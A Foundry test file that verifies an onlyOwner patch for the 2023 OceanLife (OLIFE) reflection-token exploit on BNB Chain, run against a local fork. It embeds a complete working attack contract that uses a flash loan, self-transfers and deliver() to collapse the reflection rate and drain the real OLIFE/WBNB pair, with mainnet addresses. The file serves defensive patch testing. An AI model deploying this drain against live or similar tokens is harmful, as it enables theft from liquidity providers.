// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the OceanLife (OLIFE) reflection-rate collapse (April 2023).
//
// The fix (patch/fix.diff): deliver() gets the token's existing onlyOwner() modifier,
// so a stranger can no longer burn reflection units out of the global _rTotal and
// collapse currentRate. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/OceanLife.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-04-OLIFE_exp --match-path test/OLIFE_patch.sol -vv

interface IERC20Min {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

interface IOceanLife {
    function balanceOf(address account) external view returns (uint256);
    function deliver(uint256 tAmount) external;
    function transfer(address recipient, uint256 amount) external returns (bool);
    function owner() external view returns (address);
    function totalFees() external view returns (uint256);
    function isExcluded(address account) external view returns (bool);
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDVM {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IERC20Min constant WBNB = IERC20Min(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IOceanLife constant OLIFE = IOceanLife(0xb5a0Ce3Acd6eC557d39aFDcbC93B07a1e1a9e3fa);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPair constant PAIR = IPair(0x915C2DFc34e773DC3415Fe7045bB1540F8BDAE84);
address constant DODO = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;

/// The DeFiHackLabs attack from test/OLIFE_exp.sol (the same code as the Playground's
/// OceanDrain exploit), moved into its own contract so it can run against both versions.
contract OceanDrain {
    uint256 internal constant FLASHLOAN_WBNB_AMOUNT = 969 * 1e18;

    function run() external {
        IDVM(DODO).flashLoan(FLASHLOAN_WBNB_AMOUNT, 0, address(this), new bytes(1));
    }

    function loopTransfer(uint256 num) internal {
        uint256 i;
        while (i < num) {
            uint256 amount = OLIFE.balanceOf(address(this));
            OLIFE.transfer(address(this), amount);
            i++;
        }
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        address[] memory swapPath = new address[](2);
        swapPath[0] = address(WBNB);
        swapPath[1] = address(OLIFE);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            FLASHLOAN_WBNB_AMOUNT, 0, swapPath, address(this), block.timestamp
        );

        loopTransfer(19);

        OLIFE.deliver(66_859_267_695_870_000);

        (uint256 oldOlifeReserve, uint256 bnbReserve,) = PAIR.getReserves();
        uint256 newolifeReserve = OLIFE.balanceOf(address(PAIR));
        uint256 amountin = newolifeReserve - oldOlifeReserve;
        uint256 swapAmount = amountin * 9975 * bnbReserve / (oldOlifeReserve * 10_000 + amountin * 9975);

        PAIR.swap(0, swapAmount, address(this), "");

        WBNB.transfer(DODO, FLASHLOAN_WBNB_AMOUNT);
    }
}

contract OLIFEPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb5a0ce3acd6ec557d39afdcbc93b07a1e1a9e3fa.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 27_470_678);
        vm.label(address(OLIFE), "OceanLife");
        vm.label(address(PAIR), "OLIFE/WBNB pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(OLIFE), code);
    }

    function _buyOlife(address who, uint256 wbnbIn) internal returns (uint256 got) {
        deal(address(WBNB), who, wbnbIn);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(OLIFE);
        vm.startPrank(who);
        WBNB.approve(address(ROUTER), wbnbIn);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbIn, 0, path, who, block.timestamp);
        vm.stopPrank();
        got = OLIFE.balanceOf(who);
    }

    /// Control: the unpatched token lets the attacker drain the pair's WBNB.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        OceanDrain attacker = new OceanDrain();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit WBNB", profit, 18);
        assertGt(profit, 32 ether, "vulnerable pair should be drained");
        assertLt(WBNB.balanceOf(address(PAIR)), 1e15, "pair WBNB emptied");
    }

    /// The patched token: deliver() reverts for the attacker, the whole flash loan unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        uint256 pairOlifeBefore = OLIFE.balanceOf(address(PAIR));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();

        OceanDrain attacker = new OceanDrain();
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(OLIFE.balanceOf(address(PAIR)), pairOlifeBefore, "pair OLIFE balance not inflated");
        assertEq(r0After, r0Before);
        assertEq(r1After, r1Before);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Ordinary token use is unchanged: a buy and a taxed transfer between holders still
    /// work, and the recipient gets the amount minus the 11% fee (plus a little reflection).
    function test_patched_buyAndTransferStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 bought = _buyOlife(alice, 1 ether);
        assertGt(bought, 0, "alice bought OLIFE");

        uint256 amount = bought / 2;
        vm.prank(alice);
        OLIFE.transfer(bob, amount);
        uint256 bobGot = OLIFE.balanceOf(bob);
        emit log_named_decimal_uint("patched: alice sent", amount, 9);
        emit log_named_decimal_uint("patched: bob received", bobGot, 9);
        assertGe(bobGot, amount * 89 / 100, "bob gets amount minus the 11% fee");
        assertLe(bobGot, amount * 90 / 100, "reflection adds only a small share");
    }

    /// deliver() still works for the owner, the role the token already trusts with its fees
    /// and exclusions. OLIFE's ownership is renounced (owner() reads address(0) in the PoC's
    /// state and on BSC today), so the test writes an owner into Ownable's slot 0 to show the
    /// gate lets a real owner through and still refuses everyone else.
    function test_patched_ownerCanStillDeliver() public {
        _applyPatch();
        address ownerAcct = makeAddr("owner");
        assertEq(OLIFE.owner(), address(0), "ownership is renounced");
        vm.store(address(OLIFE), bytes32(uint256(0)), bytes32(uint256(uint160(ownerAcct))));
        assertEq(OLIFE.owner(), ownerAcct);

        uint256 held = _buyOlife(ownerAcct, 1 ether);
        uint256 feesBefore = OLIFE.totalFees();
        uint256 pairBefore = OLIFE.balanceOf(address(PAIR));
        vm.prank(ownerAcct);
        OLIFE.deliver(held / 10);
        assertEq(OLIFE.totalFees(), feesBefore + held / 10, "delivered amount booked as fees");
        assertLt(OLIFE.balanceOf(ownerAcct), held, "owner's balance went down");
        assertGt(OLIFE.balanceOf(address(PAIR)), pairBefore, "holders, incl. the pair, gain reflections");

        // A non-owner is still refused.
        address mallory = makeAddr("mallory");
        _buyOlife(mallory, 1 ether);
        vm.prank(mallory);
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        OLIFE.deliver(1);
    }
}
